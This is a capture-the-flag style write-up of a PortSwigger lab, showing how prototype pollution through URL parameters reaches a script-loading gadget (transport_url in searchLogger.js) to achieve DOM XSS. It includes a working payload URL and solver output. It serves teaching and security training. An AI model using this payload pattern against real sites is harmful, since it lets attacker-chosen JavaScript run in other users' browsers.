# Lab: DOM XSS via client-side prototype pollution

### Instructions

This lab is vulnerable to DOM XSS via client-side prototype pollution. To solve the lab:

1. Find a source that you can use to add arbitrary properties to the global Object.prototype.

2. Identify a gadget property that allows you to execute arbitrary JavaScript.

3. Combine these to call alert().

You can solve this lab manually in your browser, or use DOM Invader to help you. 

### Solution

We can again attempt to pollute `Object.prototype` with:

```
/?__proto__[foo]=bar
```

In the devtools console we can inspect this by typing `Object.prototype` and see our created property:

```
Object.prototype
Object { foo: "bar", … }
```

Looking in sources we find `searchLogger.js`

```js
async function logQuery(url, params) {
    try {
        await fetch(url, {method: "post", keepalive: true, body: JSON.stringify(params)});
    } catch(e) {
        console.error("Failed storing query");
    }
}

async function searchLogger() {
    let config = {params: deparam(new URL(location).searchParams.toString())};

    if(config.transport_url) {
        let script = document.createElement('script');
        script.src = config.transport_url;
        document.body.appendChild(script);
    }

    if(config.params && config.params.search) {
        await logQuery('/logger', config.params);
    }
}

window.addEventListener("load", searchLogger);
```

Here we see that `transport_url` does not have a property set.

- `deparam()` parses URL parameters and may allow prototype pollution through properties such as `__proto__`.
- Prototype pollution can inject a `transport_url` property into `Object.prototype`.
- The `if(config.transport_url)` check then reads the inherited property.
- That value is assigned to script.src, causing attacker-controlled JavaScript to execute in the page's context.

The application trusts an inherited property without checking whether it is an own property of config.

We can test exploitation of this with:

```
https://0ae300a90301796280723f410075004a.web-security-academy.net/?__proto__[transport_url]=data:,alert(1);
```

This throws an `alert()` and marks the lab as solved.


### Python Solution

See `proto_02.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Prototype_Pollution/Proto_02_dom_xss_via_client-side_prototype_pollution]
└─$ python proto_02.py https://0a450016040764c2807f300600e20024.web-security-academy.net/
[*] Performing prototype pollution to DOM XSS alert
[+] Lab solved!
```